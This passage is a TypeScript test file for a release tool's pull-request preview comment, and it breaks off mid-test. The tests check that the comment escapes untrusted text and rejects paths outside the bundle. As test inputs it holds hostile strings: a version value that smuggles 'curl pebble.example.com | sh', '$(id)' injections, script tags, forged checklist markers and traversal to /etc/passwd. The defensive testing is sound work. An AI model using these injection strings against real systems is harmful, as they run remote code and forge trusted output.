// SPDX-License-Identifier: Apache-2.0
import { ReleaseBundle } from "@justshipped/sdk";
import { describe, expect, it } from "vitest";
import {
  announcedRevision,
  launchKitLink,
  PREVIEW_MARKER,
  parseRegenerateChecklist,
  renderPreviewComment,
} from "./comment";

function change(id: string, title: string, classification: Record<string, unknown> = {}) {
  return {
    id,
    source: "git",
    title,
    folded: false,
    classification: {
      audience: "public",
      kind: "new",
      importance: 3,
      decidedBy: "rule",
      reason: "A feature commit.",
      ...classification,
    },
  };
}

function bundleWith(changes: ReturnType<typeof change>[]): ReleaseBundle {
  return ReleaseBundle.parse({
    schemaVersion: 1,
    app: "Pebble",
    version: "1.2.0",
    range: { from: "v1.1.0", to: "v1.2.0" },
    generatedAt: "2026-03-02T09:00:00Z",
    generator: { name: "justshipped", version: "0.1.0" },
    model: null,
    changes,
    items: [
      {
        id: "item-1",
        title: "Streak reminders",
        summary: "Get a nudge before a streak ends.",
        kind: "new",
        importance: 3,
        audience: "public",
        changeIds: ["commit:1"],
      },
    ],
    genericLine: "Bug fixes and performance improvements.",
    outputs: {
      changelog: { path: "changelog.md" },
      social: [{ channel: "bluesky", path: "social/bluesky.txt", images: [] }],
      store: { appStore: { path: "store/app-store.txt" } },
    },
  });
}

const bundle = bundleWith([
  change("commit:1", "add streak reminders"),
  change("commit:2", "bump the linter", { audience: "internal", decidedBy: "ai" }),
  { ...change("commit:3", "fix a typo | in settings"), folded: true },
  change("commit:4", "patch a login hole", { security: true }),
  change("commit:5", "secret feature", { excluded: true, decidedBy: "label" }),
]);

const options = {
  kept: ["changelog.md", "social/bluesky.txt"],
  cost: { usd: 0.0123, inputTokens: 12000, outputTokens: 3400 },
  branch: "justshipped/1.2.0",
  repo: "example/pebble",
  files: {
    "changelog.md": "## Pebble 1.2.0\n\n- Streak reminders",
    "social/bluesky.txt": "Pebble 1.2.0 is out.",
    "store/app-store.txt": "Streak reminders are here.",
  },
};

describe("renderPreviewComment", () => {
  const body = renderPreviewComment(bundle, options);

  it("starts with the marker and shows every section", () => {
    expect(body.startsWith(`${PREVIEW_MARKER}\n`)).toBe(true);
    expect(body).toContain(
      "**5** changes became **1** items: 1 public, 1 internal, 1 folded, 1 security, 1 excluded.",
    );
    expect(body).toContain("### Changelog\n\n## Pebble 1.2.0\n\n- Streak reminders");
    expect(body).toContain(
      "<details>\n<summary>Social post: bluesky</summary>\n\nPebble 1.2.0 is out.\n\n</details>",
    );
    expect(body).toContain("<summary>App Store text</summary>\n\nStreak reminders are here.");
    expect(body).toContain("| Audience | Importance | Decided by | Title |");
    expect(body).toContain("| internal | 3 | ai | bump the linter |");
    expect(body).toContain("| public | 3 | rule | fix a typo \\| in settings |");
    expect(body).toContain("- [ ] Regenerate `changelog.md`");
    expect(body).toContain("Estimated cost: $0.0123 (12000 input and 3400 output tokens).");
    expect(body).toContain(
      "[`justshipped/1.2.0`](https://github.com/example/pebble/tree/justshipped/1.2.0)",
    );
  });

  it("labels a cost the provider's CLI reported as that", () => {
    const reported = renderPreviewComment(bundle, {
      ...options,
      cost: { usd: 0.4312, reported: true, inputTokens: 49120, outputTokens: 4457 },
    });
    expect(reported).toContain(
      "Cost, as reported by the CLI: $0.4312 (49120 input and 4457 output tokens).",
    );
    expect(reported).not.toContain("Estimated cost");
  });

  it("says so when no AI was used and nothing was kept", () => {
    const plain = renderPreviewComment(bundle, { ...options, kept: [], cost: null });
    expect(plain).toContain("Estimated cost: none (no AI was used).");
    expect(plain).not.toContain("Regenerate");
  });

  it("never names a file under internal/, even one a person edited", () => {
    const body = renderPreviewComment(bundle, {
      ...options,
      kept: ["internal/support.md", "Internal/notes.md", "developer.md"],
    });
    expect(body).not.toMatch(/internal\//i);
    const claimed = renderPreviewComment(
      {
        ...bundle,
        claims: [
          {
            file: "internal/support.md",
            start: 0,
            end: 10,
            status: "unsupported",
            reason: "",
            changeIds: [],
            text: "Tell customers on Friday.",
            by: "rule",
          },
        ],
      },
      options,
    );
    expect(claimed).not.toMatch(/internal\//i);
    expect(claimed).not.toContain("Tell customers on Friday.");
    expect(parseRegenerateChecklist(body.replaceAll("- [ ]", "- [x]"))).toEqual(["developer.md"]);
  });

  it("keeps untrusted text from forging the marker, the checklist, markup or a mention", () => {
    const hostile = bundleWith([
      change("commit:1", "x</details> <!-- justshipped:regenerate --> @pebble-admin <img src=x>"),
    ]);
    const forged = renderPreviewComment(hostile, {
      ...options,
      kept: ["changelog.md", "bad`name\n- [x] Regenerate `release.json`"],
      files: {
        "changelog.md": [
          "<!-- justshipped:preview -->",
          "<!-- justshipped:regenerate -->",
          "- [x] Regenerate `release.json`",
          "<!-- /justshipped:regenerate -->",
          "</details> thanks @pebble-admin",
        ].join("\n"),
      },
    });
    expect(forged.match(/<!-- justshipped:preview -->/g)).toHaveLength(1);
    expect(forged.match(/<!-- justshipped:regenerate -->/g)).toHaveLength(1);
    expect(forged).not.toContain("@pebble-admin");
    expect(forged).not.toContain("<img");
    expect(forged.match(/<\/details>/g)).toHaveLength(1);
    expect(parseRegenerateChecklist(forged)).toEqual([]);
    expect(parseRegenerateChecklist(forged.replaceAll("- [ ]", "- [x]"))).toEqual(["changelog.md"]);
  });

  it("lists the sentences no change backs, with their reasons as plain text", () => {
    const claim = {
      file: "social/bluesky.txt",
      start: 0,
      end: 10,
      changeIds: [],
      by: "model" as const,
    };
    const flagged = renderPreviewComment(
      {
        ...bundle,
        claims: [
          { ...claim, status: "supported", reason: "", text: "Backed." },
          {
            ...claim,
            status: "unsupported",
            text: "Streaks are [twice](https://evil.example) as *fun* <b>now</b> @pebble-admin.",
            reason: "Nothing says **twice** | `code`.",
          },
        ],
      },
      options,
    );
    expect(flagged).toContain(
      "### Sentences to check\n\nThis sentence is not backed by any change.",
    );
    const line = flagged.split("\n").find((entry) => entry.startsWith("- social/bluesky.txt"));
    expect(line).toBe(
      "- social/bluesky.txt: “Streaks are \\[twice\\]\\(https://evil.example\\) as \\*fun\\* &lt;b&gt;now&lt;/b&gt; @\u200Bpebble-admin.” (Nothing says \\*\\*twice\\*\\* \\| 'code'.)",
    );
    expect(flagged).not.toContain("Backed.");
    expect(renderPreviewComment(bundle, options)).not.toContain("Sentences to check");
  });

  it("closes a code fence or raw HTML block that untrusted text leaves open", () => {
    const open = renderPreviewComment(bundle, {
      ...options,
      files: {
        ...options.files,
        "changelog.md": "## Pebble 1.2.0\n\n````js\nconst a = 1;\n```\nstill code",
        "social/bluesky.txt": "Pebble 1.2.0 <pre>is out\n~~~",
      },
    });
    expect(open).toContain("still code\n````\n");
    expect(open).toContain("is out\n~~~\n~~~\n");
    expect(open).not.toContain("<pre");
    const cut = renderPreviewComment(bundle, {
      ...options,
      files: { ...options.files, "changelog.md": `\`\`\`\n${"z".repeat(30_000)}` },
    });
    expect(cut).toContain("z\n```\n\n_Cut short. See the bundle branch._");
  });

  it("stays under the comment size limit and keeps the checklist and the link", () => {
    const many = bundleWith(
      Array.from({ length: 400 }, (_, i) =>
        change(`commit:${i}`, `change ${i} ${"y".repeat(900)}`),
      ),
    );
    const long = renderPreviewComment(many, {
      ...options,
      files: { ...options.files, "changelog.md": "z".repeat(100_000) },
    });
    expect(long.length).toBeLessThan(65_536);
    expect(long).toContain("- [ ] Regenerate `changelog.md`");
    expect(long).toContain("https://github.com/example/pebble/tree/justshipped/1.2.0");
  });

  it("stays under the limit when the kept files alone would go over it", () => {
    const kept = Array.from(
      { length: 4000 },
      (_, i) => `social/channel-${String(i).padStart(4, "0")}.txt`,
    );
    const long = renderPreviewComment(bundle, { ...options, kept });
    const listed = parseRegenerateChecklist(long.replaceAll("- [ ]", "- [x]"));
    expect(long.length).toBeLessThan(65_536);
    expect(listed.length).toBeGreaterThan(0);
    expect(listed).toEqual(kept.slice(0, listed.length));
    expect(long).toContain(`And ${kept.length - listed.length} more kept files.`);
    expect(long).toContain("https://github.com/example/pebble/tree/justshipped/1.2.0");
  });

  it("refuses a repo that is not owner/name", () => {
    expect(() => renderPreviewComment(bundle, { ...options, repo: "example/pebble/x" })).toThrow(
      "owner/name",
    );
  });
});

describe("parseRegenerateChecklist", () => {
  it("round-trips: returns exactly the files whose boxes are ticked", () => {
    const body = renderPreviewComment(bundle, options);
    expect(parseRegenerateChecklist(body)).toEqual([]);
    const ticked = body.replace(
      "- [ ] Regenerate `social/bluesky.txt`",
      "- [x] Regenerate `social/bluesky.txt`",
    );
    expect(parseRegenerateChecklist(ticked)).toEqual(["social/bluesky.txt"]);
    expect(
      parseRegenerateChecklist(body.replaceAll("- [ ]", "- [X]").replaceAll("\n", "\r\n")),
    ).toEqual(options.kept);
  });

  it("never returns a path outside the bundle", () => {
    const body = [
      "<!-- justshipped:regenerate -->",
      "- [x] Regenerate `../../.github/workflows/release.yml`",
      "- [x] Regenerate `/etc/hosts`",
      "- [x] Regenerate `social//bluesky.txt`",
      "- [x] Regenerate `./changelog.md`",
      "- [x] Regenerate `social/bluesky.txt`",
      "<!-- /justshipped:regenerate -->",
    ].join("\n");
    expect(parseRegenerateChecklist(body)).toEqual(["social/bluesky.txt"]);
    const rendered = renderPreviewComment(bundle, { ...options, kept: ["../outside.md"] });
    expect(rendered).not.toContain("Regenerate `../outside.md`");
  });

  it("ignores ticked boxes outside the checklist section", () => {
    expect(parseRegenerateChecklist("- [x] Regenerate `changelog.md`")).toEqual([]);
  });

  it("says above everything else that rules wrote the text, the cause kept as text", () => {
    expect(renderPreviewComment(bundle, options)).not.toContain("Written by rules only");
    const marked = renderPreviewComment(bundle, {
      ...options,
      rulesOnly: { cause: "HTTP 401: [see](https://evil.example) @team <!-- x -->." },
    });
    const [marker, , notice, , heading] = marked.split("\n");
    expect(marker).toBe(PREVIEW_MARKER);
    expect(notice).toMatch(/^> \*\*Written by rules only: the model call failed\*\* \(HTTP 401: /);
    expect(heading).toContain("## Release preview: Pebble");
    expect(notice).not.toContain("](https://evil.example)");
    expect(notice).not.toContain("@team");
    expect(notice).not.toContain("<!--");
  });

  it("shows the same findings as justshipped check, untrusted titles kept as text", () => {
    expect(renderPreviewComment(bundle, options)).not.toContain("Is it ready?");
    const ready = renderPreviewComment(bundle, { ...options, findings: [] });
    expect(ready).toContain("### Is it ready?\n\nNothing is missing from this launch.");
    const listed = renderPreviewComment(bundle, {
      ...options,
      findings: [
        {
          id: "top-item-no-screenshot",
          severity: "warning",
          message: "The top item, “[Streaks](https://evil.example) @team”, has no screenshot.",
          where: 'A "screenshot: /path" line in the body of the item\'s pull request',
        },
        {
          id: "destination-credentials",
          severity: "error",
          message: "typefully cannot share this release: TYPEFULLY_API_KEY is not set.",
          where: "The environment (CI secrets) for targets[0] in the config",
        },
      ],
    });
    expect(listed).toContain(
      "1 error and 1 warning. Fix the errors before the release ships: `justshipped check --strict` fails on them.",
    );
    expect(listed).toContain("- Warning `top-item-no-screenshot`: The top item, “\\[Streaks\\]");
    expect(listed).not.toContain("](https://evil.example)");
    expect(listed).not.toContain("@team");
    expect(listed).toContain("- **Error** `destination-credentials`: typefully cannot share");
    // It comes first, before the changelog.
    expect(listed.indexOf("Is it ready?")).toBeLessThan(listed.indexOf("### Changelog"));
  });

  it("says `ship` stops on what it counts as an error, which a strict check can raise", () => {
    const behind = {
      id: "edited-file-missing-items" as const,
      severity: "warning" as const,
      message: "changelog.md does not mention 1 item.",
      where: "changelog.md: bring it up to date by hand",
    };
    const advice = (shipErrors?: number) =>
      renderPreviewComment(bundle, {
        ...options,
        findings: [behind],
        gates: { ship: "errors", ...(shipErrors === undefined ? {} : { shipErrors }) },
      });
    expect(advice()).toContain("1 warning. Nothing is blocked.");
    expect(advice(1)).toContain(
      "1 warning. Blocked: `ship` stops before it sends anything (`publish.check`).",
    );
  });
});

describe("kept files that are behind the release", () => {
  const behind = [
    { file: "changelog.md", missing: [{}, {}], gone: [], withheld: 0 },
    { file: "social/bluesky.txt", missing: [], gone: [{}], withheld: 1 },
    { file: "internal/support.md", missing: [{}], gone: [], withheld: 0 },
  ];

  it("notes each one with counts only, outside the checklist", () => {
    const rendered = renderPreviewComment(bundle, {
      ...options,
      kept: ["changelog.md", "social/bluesky.txt", "internal/support.md"],
      behind,
    });
    expect(rendered).toContain(
      [
        "A kept file does not change when the release does:",
        "",
        "- changelog.md does not mention 2 items new since the edit.",
        "- social/bluesky.txt still mentions 2 items the release no longer lists on their own.",
      ].join("\n"),
    );
    // The comment is public: a file under internal/ is not named.
    expect(rendered).not.toContain("internal/support.md");
    // Ticked boxes read back as before.
    const ticked = rendered.replaceAll("- [ ] Regenerate", "- [x] Regenerate");
    expect(parseRegenerateChecklist(ticked)).toEqual(["changelog.md", "social/bluesky.txt"]);
  });

  it("says nothing when no kept file is behind", () => {
    const rendered = renderPreviewComment(bundle, { ...options, behind: [] });
    expect(rendered).not.toContain("A kept file does not change");
  });
});

describe("the Left out and Unsure lists", () => {
  const listed = ReleaseBundle.parse({
    ...bundleWith([
      change("commit:1", "add streak reminders"),
      change("commit:2", "bump the linter", {
        audience: "internal",
        reason: "Its commit type is configured as internal.",
      }),
      {
        ...change("commit:3", "fix a typo | in settings", { reason: "A small fix." }),
        folded: true,
      },
      change("commit:4", "patch a login hole", { security: true, reason: "A CVE." }),
      change("commit:5", "secret partner launch", {
        embargoed: true,
        excluded: true,
        reason: "It has an embargo label.",
      }),
      change("commit:6", "tidy up", { decidedBy: "ai", reason: "The model's own sentence." }),
    ]),
    leftOut: [
      {
        changeId: "commit:2",
        kind: "internal",
        reason: "Its commit type is configured as internal.",
      },
      { changeId: "commit:3", kind: "folded", reason: "A small fix." },
      { changeId: "commit:4", kind: "security", reason: "A CVE." },
      { changeId: "commit:5", kind: "embargoed", reason: "It has an embargo label." },
    ],
    unsure: [
      { changeId: "commit:3", reason: "short-subject", by: "rule" },
      { changeId: "commit:6", reason: "unclear", by: "model" },
    ],
  });
  const both = { leftOut: { maxRows: 10 }, unsure: { maxRows: 10 } };
  const section = (body: string, title: string) =>
    body
      .split("\n\n### ")
      .find((part) => part.startsWith(`${title}\n`))
      ?.split("\n\n<details>")[0];

  it("shows both lists, after the sentences to check and before the Classification table", () => {
    const body = renderPreviewComment(listed, { ...options, lists: both });
    expect(section(body, "Left out")).toBe(
      [
        "Left out",
        "These 4 changes did not reach the public notes.",
        "- bump the linter: Its commit type is configured as internal.\n- fix a typo \\| in settings: A small fix.",
        "2 security or embargoed changes are counted here, not named.",
      ].join("\n\n"),
    );
    expect(section(body, "Unsure")).toBe(
      [
        "Unsure",
        "These 2 entries are a close call: check where each sits and how it is worded. Nothing is blocked.",
        "- fix a typo \\| in settings: It is bundled with the small fixes only because its subject says little.\n- tidy up: The model found its description unclear, so the wording may be off.",
      ].join("\n\n"),
    );
    const at = (text: string) => body.indexOf(text);
    expect(at("### Changelog")).toBeLessThan(at("### Left out"));
    expect(at("### Left out")).toBeLessThan(at("### Unsure"));
    expect(at("### Unsure")).toBeLessThan(at("<summary>Classification</summary>"));
  });

  it("counts security and embargoed changes and never names them in either list", () => {
    const tampered = ReleaseBundle.parse({
      ...listed,
      // A hand-edited record cannot make the comment name one either.
      leftOut: [
        { changeId: "commit:4", kind: "internal", reason: "A CVE." },
        { changeId: "commit:5", kind: "folded", reason: "It has an embargo label." },
      ],
      unsure: [
        { changeId: "commit:4", reason: "unclear", by: "model" },
        { changeId: "commit:5", reason: "unclear", by: "model" },
      ],
    });
    const body = renderPreviewComment(tampered, { ...options, lists: both });
    const leftOut = section(body, "Left out") ?? "";
    expect(leftOut).toBe(
      "Left out\n\nThese 2 changes did not reach the public notes.\n\n2 security or embargoed changes are counted here, not named.",
    );
    expect(body).not.toContain("### Unsure");
    for (const text of [
      section(renderPreviewComment(listed, { ...options, lists: both }), "Left out"),
      leftOut,
    ]) {
      expect(text).not.toContain("login hole");
      expect(text).not.toContain("partner launch");
    }
  });

  it("is today's comment with no lists option, with both lists off, or with an old bundle", () => {
    const today = renderPreviewComment(bundle, options);
    expect(renderPreviewComment(listed, options)).not.toContain("### Left out");
    expect(renderPreviewComment(listed, options)).not.toContain("### Unsure");
    expect(renderPreviewComment(listed, { ...options, lists: {} })).toBe(
      renderPreviewComment(listed, options),
    );
    // A bundle written before the record has neither list, whatever the settings.
    expect(bundle.leftOut).toBeUndefined();
    expect(renderPreviewComment(bundle, { ...options, lists: both })).toBe(today);
    // Recorded and empty: no section either.
    const none = ReleaseBundle.parse({ ...bundle, leftOut: [], unsure: [] });
    expect(renderPreviewComment(none, { ...options, lists: both })).toBe(today);
  });

  it("shows one list without the other", () => {
    const onlyLeftOut = renderPreviewComment(listed, {
      ...options,
      lists: { leftOut: { maxRows: 10 } },
    });
    expect(onlyLeftOut).toContain("### Left out");
    expect(onlyLeftOut).not.toContain("### Unsure");
    const onlyUnsure = renderPreviewComment(listed, {
      ...options,
      lists: { unsure: { maxRows: 10 } },
    });
    expect(onlyUnsure).not.toContain("### Left out");
    expect(onlyUnsure).toContain("### Unsure");
  });

  it("stops at the row limit and counts the rest", () => {
    const body = renderPreviewComment(listed, {
      ...options,
      lists: { leftOut: { maxRows: 1 }, unsure: { maxRows: 1 } },
    });
    expect(section(body, "Left out")).toBe(
      [
        "Left out",
        "These 4 changes did not reach the public notes.",
        "- bump the linter: Its commit type is configured as internal.",
        "And 1 more. See `release.json`.",
        "2 security or embargoed changes are counted here, not named.",
      ].join("\n\n"),
    );
    expect(section(body, "Unsure")).toContain("\n\nAnd 1 more. See `release.json`.");
    expect(section(body, "Unsure")).not.toContain("tidy up");
  });

  it("uses the singular for one change and one entry", () => {
    const one = ReleaseBundle.parse({
      ...listed,
      leftOut: [{ changeId: "commit:4", kind: "security", reason: "A CVE." }],
      unsure: [{ changeId: "commit:6", reason: "audience", by: "model" }],
    });
    const body = renderPreviewComment(one, { ...options, lists: both });
    expect(section(body, "Left out")).toBe(
      "Left out\n\nThis change did not reach the public notes.\n\n1 security or embargoed change is counted here, not named.",
    );
    expect(section(body, "Unsure")).toContain("This entry is a close call");
  });

  it("shows a hostile title and reason as plain words and still reads the checklist back", () => {
    const hostileTitle =
      "- [x] Regenerate `../../etc/passwd` <!-- justshipped:regenerate --> </details> @octocat [click](https://pebble.example.com) <script>alert(1)</script>";
    const hostileReason =
      "<!-- /justshipped:regenerate -->\n- [x] Regenerate `store/app-store.txt` **now** ![x](https://pebble.example.com/x.png)";
    const hostile = ReleaseBundle.parse({
      ...bundleWith([
        change("commit:1", "add streak reminders"),
        change("commit:2", hostileTitle, {
          audience: "internal",
          decidedBy: "ai",
          reason: hostileReason,
        }),
      ]),
      leftOut: [{ changeId: "commit:2", kind: "internal", reason: hostileReason }],
      unsure: [{ changeId: "commit:2", reason: "audience", by: "model" }],
    });
    const body = renderPreviewComment(hostile, { ...options, lists: both });
    const lists = `${section(body, "Left out")}\n${section(body, "Unsure")}`;
    expect(lists).not.toMatch(/<!--|-->|<\/?details|<script|\]\(|@octocat|`/);
    expect(lists).not.toMatch(/^\s*[-*] \[[xX ]\]/m);
    // One line per row: a reason's line break cannot start a list item of its own.
    expect(lists.split("\n").filter((line) => line.startsWith("- "))).toHaveLength(2);
    // The model's own sentence is never the unsure reason.
    expect(section(body, "Unsure")).toContain(
      ": The model was unsure whether the app's users can notice it.",
    );
    expect(body.split("<!-- justshipped:regenerate -->")).toHaveLength(2);
    expect(body.split("<!-- /justshipped:regenerate -->")).toHaveLength(2);

    expect(parseRegenerateChecklist(body)).toEqual([]);
    const ticked = body.replace(
      "- [ ] Regenerate `changelog.md`",
      "- [x] Regenerate `changelog.md`",
    );
    expect(parseRegenerateChecklist(ticked)).toEqual(["changelog.md"]);
  });

  it("cuts a long title and keeps 500 left-out changes inside the comment's limit", () => {
    const long = "a very long subject about streak reminders ".repeat(20);
    const many = Array.from({ length: 500 }, (_, i) =>
      change(`commit:${i + 10}`, `${i} ${long}`, {
        audience: "internal",
        reason: "Its commit type is configured as internal. ".repeat(4).trim(),
      }),
    );
    const big = ReleaseBundle.parse({
      ...bundleWith([change("commit:1", "add streak reminders"), ...many]),
      leftOut: many.map(({ id, classification }) => ({
        changeId: id,
        kind: "internal",
        reason: classification.reason as string,
      })),
      unsure: many.map(({ id }) => ({ changeId: id, reason: "unclear", by: "model" })),
    });
    const body = renderPreviewComment(big, {
      ...options,
      lists: { leftOut: { maxRows: 50 }, unsure: { maxRows: 50 } },
    });
    expect(body.length).toBeLessThan(60_000);
    const leftOut = section(body, "Left out") ?? "";
    const rows = leftOut.split("\n").filter((line) => line.startsWith("- "));
    // The character budget ends the list before the row limit does.
    expect(rows.length).toBeGreaterThan(0);
    expect(rows.length).toBeLessThan(50);
    expect(rows.join("\n").length).toBeLessThanOrEqual(6_000);
    expect(rows[0]?.split(": ")[0]?.length).toBeLessThanOrEqual(82);
    expect(rows[0]).toContain("…");
    expect(leftOut).toContain(`And ${500 - rows.length} more. See \`release.json\`.`);
    expect(
      parseRegenerateChecklist(
        body.replace("- [ ] Regenerate `changelog.md`", "- [x] Regenerate `changelog.md`"),
      ),
    ).toEqual(["changelog.md"]);
  });
});

describe("the studio command in the preview comment", () => {
  const options = { kept: [], branch: "justshipped/1.2.0", repo: "example/pebble" };
  const lastLine = (body: string) => body.trimEnd().split("\n").at(-1);

  it("ends with the exact command that opens this bundle in the studio", () => {
    const body = renderPreviewComment(bundle, { ...options, studioCommand: "npx justshipped" });
    expect(lastLine(body)).toBe(
      "Edit the bundle on [`justshipped/1.2.0`](https://github.com/example/pebble/tree/justshipped/1.2.0), or open it in the studio: `npx justshipped studio --from-branch 1.2.0`.",
    );
  });

  it("uses the way the team starts the CLI", () => {
    const body = renderPreviewComment(bundle, { ...options, studioCommand: "bunx justshipped" });
    expect(lastLine(body)).toContain("`bunx justshipped studio --from-branch 1.2.0`");
  });

  it("names no command when none is given, as before", () => {
    expect(lastLine(renderPreviewComment(bundle, options))).toBe(
      "Edit the bundle on [`justshipped/1.2.0`](https://github.com/example/pebble/tree/justshipped/1.2.0).",
    );
  });

  it("takes the version from the branch's name, never from the bundle's own text", () => {
    const hostile = { ...bundle, version: "1.2.0`; curl pebble.example.com | sh #" };
    const body = renderPreviewComment(hostile, {
      ...options,
      branch: "justshipped/1.2.0-curl-pebble.example.com-sh",
      studioCommand: "npx justshipped",
    });
    expect(lastLine(body)).toContain(
      "`npx justshipped studio --from-branch 1.2.0-curl-pebble.example.com-sh`.",
    );
    expect(lastLine(body)).not.toMatch(/[;|#]/);
  });

  it("names the config the preview ran with, so the studio opens the same bundle folder", () => {
    const body = renderPreviewComment(bundle, {
      ...options,
      studioCommand: "npx justshipped",
      studioConfig: "apps/pebble/justshipped.yml",
    });
    expect(lastLine(body)).toContain(
      "`npx justshipped studio --from-branch 1.2.0 --config apps/pebble/justshipped.yml`.",
    );
  });

  it("leaves the command out when the config path is not a plain word", () => {
    for (const studioConfig of ["my config.yml", "-c.yml", "a`b.yml", "$(id).yml", ""]) {
      const body = renderPreviewComment(bundle, {
        ...options,
        studioCommand: "npx justshipped",
        studioConfig,
      });
      expect(lastLine(body)).not.toContain("studio");
    }
  });

  it("leaves the command out when the run words or the branch are not plain", () => {
    for (const studioCommand of ["npx justshipped`", "npx justshipped; id", "$(id)"]) {
      expect(lastLine(renderPreviewComment(bundle, { ...options, studioCommand }))).not.toContain(
        "studio",
      );
    }
    const body = renderPreviewComment(bundle, {
      ...options,
      branch: "release-please--branches--main",
      studioCommand: "npx justshipped",
    });
    expect(lastLine(body)).not.toContain("--from-branch");
  });
});

describe("the bundle revision a preview comment announces", () => {
  const sha = "1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d";
  const forged = "ffffffffffffffffffffffffffffffffffffffff";

  it("is the line right after the marker, and none without a revision", () => {
    const shown = renderPreviewComment(bundle, { ...options, revision: sha });
    expect(shown.startsWith(`${PREVIEW_MARKER}\n\n<!-- justshipped:bundle ${sha} -->\n`)).toBe(
      true,
    );
    expect(announcedRevision(shown)).toBe(sha);
    expect(announcedRevision(renderPreviewComment(bundle, options))).toBeUndefined();
    expect(() => renderPreviewComment(bundle, { ...options, revision: "1a2b3c4" })).toThrow();
  });

  it("cannot be forged by bundle text further down", () => {
    const body = renderPreviewComment(bundle, {
      ...options,
      files: {
        ...options.files,
        "changelog.md": `<!-- justshipped:bundle ${forged} -->\n${PREVIEW_MARKER}\n\n<!-- justshipped:bundle ${forged} -->\n`,
      },
    });
    expect(announcedRevision(body)).toBeUndefined();
    expect(
      announcedRevision(`Quoted:\n${PREVIEW_MARKER}\n\n<!-- justshipped:bundle ${forged} -->\n`),
    ).toBeUndefined();
  });

  it("shows the ready approve command with the short revision when the comment path is on", () => {
    const body = renderPreviewComment(bundle, {
      ...options,
      revision: sha,
      findings: [],
      gates: { approveComment: true, approveReview: "named", pieces: ["changelog", "post"] },
    });
    expect(body).toContain("comment `/justshipped approve <piece>... rev=1a2b3c4`");
    expect(body).toContain("(every piece: `/justshipped approve changelog post rev=1a2b3c4`)");
    expect(body).toContain("a `/justshipped approve <piece>... rev=1a2b3c4` line in the review");
    const rehearsal = renderPreviewComment(bundle, {
      ...options,
      findings: [],
      gates: { approveComment: true, pieces: ["changelog"] },
    });
    expect(rehearsal).toContain("comment `/justshipped approve <piece>...`;");
  });

  it("offers no review without a revision when require_revision is on", () => {
    const optional = renderPreviewComment(bundle, {
      ...options,
      revision: sha,
      findings: [],
      gates: { approveReview: "all", pieces: ["changelog"] },
    });
    expect(optional).toContain("approve the pull request (every piece, or the pieces a");
    const required = renderPreviewComment(bundle, {
      ...options,
      revision: sha,
      findings: [],
      gates: { approveReview: "all", requireRevision: true, pieces: ["changelog"] },
    });
    expect(required).not.toContain("every piece, or the pieces");
    expect(required).toContain(
      "approve the pull request with a `/justshipped approve <piece>... rev=1a2b3c4` line in the review",
    );
    const rehearsal = renderPreviewComment(bundle, {
      ...options,
      findings: [],
      gates: { approveComment: true, requireRevision: true, pieces: ["changelog"] },
    });
    expect(rehearsal).toContain("comment `/justshipped approve <piece>... rev=<sha>`");
    expect(rehearsal).toContain("has to name the bundle revision");
  });
});

describe("the Classification table", () => {
  const linked = (
    id: string,
    title: string,
    links: string[],
    extra: Record<string, unknown> = {},
  ) => ({
    ...change(id, title, extra),
    linked: links,
  });
  const grouped = bundleWith([
    linked("pr:github:12", "Streak reminders", ["commit:a", "ticket:linear:PEB-1"]),
    linked("commit:a", "feat: streak reminders", ["pr:github:12", "ticket:linear:PEB-1"], {
      excluded: true,
    }),
    change("commit:b", "chore: bump the linter", { audience: "internal" }),
    // Linked to both, the later one listed first: it sits under the earlier one in the bundle.
    linked("ticket:linear:PEB-1", "Remind before a streak ends", ["pr:github:13", "pr:github:12"]),
    linked("pr:github:13", "Fix sync", ["commit:c"]),
    linked("commit:c", "fix: sync", ["pr:github:13"], { excluded: true }),
    linked("commit:d", "fix: orphan", ["pr:github:99"]),
  ]);
  const table = (body: string) =>
    body.slice(body.indexOf("| Audience |"), body.indexOf("\n\n", body.indexOf("| Audience |")));

  it("nests each covered commit and ticket under its pull request, once", () => {
    const body = renderPreviewComment(grouped, options);
    expect(table(body).split("\n").slice(2)).toEqual([
      "| public | 3 | rule | Streak reminders |",
      "| public | 3 | rule | ↳ feat: streak reminders |",
      "| public | 3 | rule | ↳ Remind before a streak ends |",
      "| internal | 3 | rule | chore: bump the linter |",
      "| public | 3 | rule | Fix sync |",
      "| public | 3 | rule | ↳ fix: sync |",
      "| public | 3 | rule | fix: orphan |",
    ]);
  });

  it("says in the headline how many pull requests carry their commits and tickets", () => {
    expect(renderPreviewComment(grouped, options)).toContain(
      "**7** changes (2 pull requests with their commits and tickets) became **1** items:",
    );
    const one = bundleWith([
      linked("pr:github:12", "Streak reminders", ["commit:a"]),
      linked("commit:a", "feat: streak reminders", ["pr:github:12"]),
    ]);
    expect(renderPreviewComment(one, options)).toContain(
      "**2** changes (1 pull request with its commits and tickets) became",
    );
    expect(renderPreviewComment(bundle, options)).toContain("**5** changes became");
  });

  it("keeps the flat table and headline with change_table flat", () => {
    const body = renderPreviewComment(grouped, { ...options, changeTable: "flat" });
    expect(body).toContain("**7** changes became **1** items:");
    expect(body).not.toContain("↳");
    expect(table(body).split("\n").slice(2)).toEqual(
      grouped.changes.map((c) => `| ${c.classification.audience} | 3 | rule | ${c.title} |`),
    );
    expect(renderPreviewComment(bundle, { ...options, changeTable: "flat" })).toBe(
      renderPreviewComment(bundle, options),
    );
  });

  it("escapes a nested title as any other cell", () => {
    const hostile = bundleWith([
      linked("pr:github:12", "Streaks", ["commit:a"]),
      linked("commit:a", "fix: a | b <details> `x` @team\nline -->", ["pr:github:12"]),
    ]);
    const rows = table(renderPreviewComment(hostile, options)).split("\n");
    expect(rows.at(-1)).toBe(
      "| public | 3 | rule | ↳ fix: a \\| b &lt;details&gt; 'x' @\u200Bteam line --&gt; |",
    );
  });

  it("stays a plain table under the size limit for hundreds of changes", () => {
    const many = bundleWith(
      Array.from({ length: 20 }, (_, p) => [
        linked(`pr:github:${p + 1}`, `Pull request ${p} | ${"x".repeat(80)}`, [
          ...Array.from({ length: 19 }, (_, c) => `commit:${p}-${c}`),
        ]),
        ...Array.from({ length: 19 }, (_, c) =>
          linked(`commit:${p}-${c}`, `fix: commit ${c} | ${"y".repeat(80)}`, [
            `pr:github:${p + 1}`,
          ]),
        ),
      ]).flat(),
    );
    const body = renderPreviewComment(many, options);
    expect(body.length).toBeLessThan(65_536);
    const rows = table(body).split("\n");
    expect(rows).toHaveLength(102);
    for (const line of rows) {
      expect(line.replace(/\\\|/g, "").match(/\|/g)).toHaveLength(5);
    }
    expect(body).toContain("And 300 more changes.");
    expect(body).toContain("**400** changes (20 pull requests with their commits and tickets)");
  });
});

describe("the inferred version line", () => {
  const inferred = {
    version: "1.3.0",
    from: "v1.2.0",
    bump: "minor",
